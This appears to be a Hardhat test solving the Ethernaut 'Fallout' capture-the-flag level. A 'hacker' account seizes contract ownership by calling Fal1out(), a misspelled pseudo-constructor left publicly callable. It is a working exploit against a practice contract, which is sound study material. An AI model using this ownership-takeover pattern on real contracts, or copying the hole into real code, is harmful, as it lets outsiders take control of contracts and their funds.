const { expect } = require("chai");
const { ethers } = require("hardhat");

// this one is so funny. the "constructor" is just a function with a typo

describe("Level 2 - Fallout", function () {
  it("should let anyone become owner by calling Fal1out", async function () {
    const [_, hacker] = await ethers.getSigners();

    const Fallout = await ethers.getContractFactory("Fallout");
    const fallout = await Fallout.deploy();
    await fallout.deployed();

    // owner should be zero address since nobody called Fal1out yet
    expect(await fallout.owner()).to.equal(ethers.constants.AddressZero);

    // just call the function lol
    await fallout.connect(hacker).Fal1out();
    expect(await fallout.owner()).to.equal(hacker.address);
  });
});
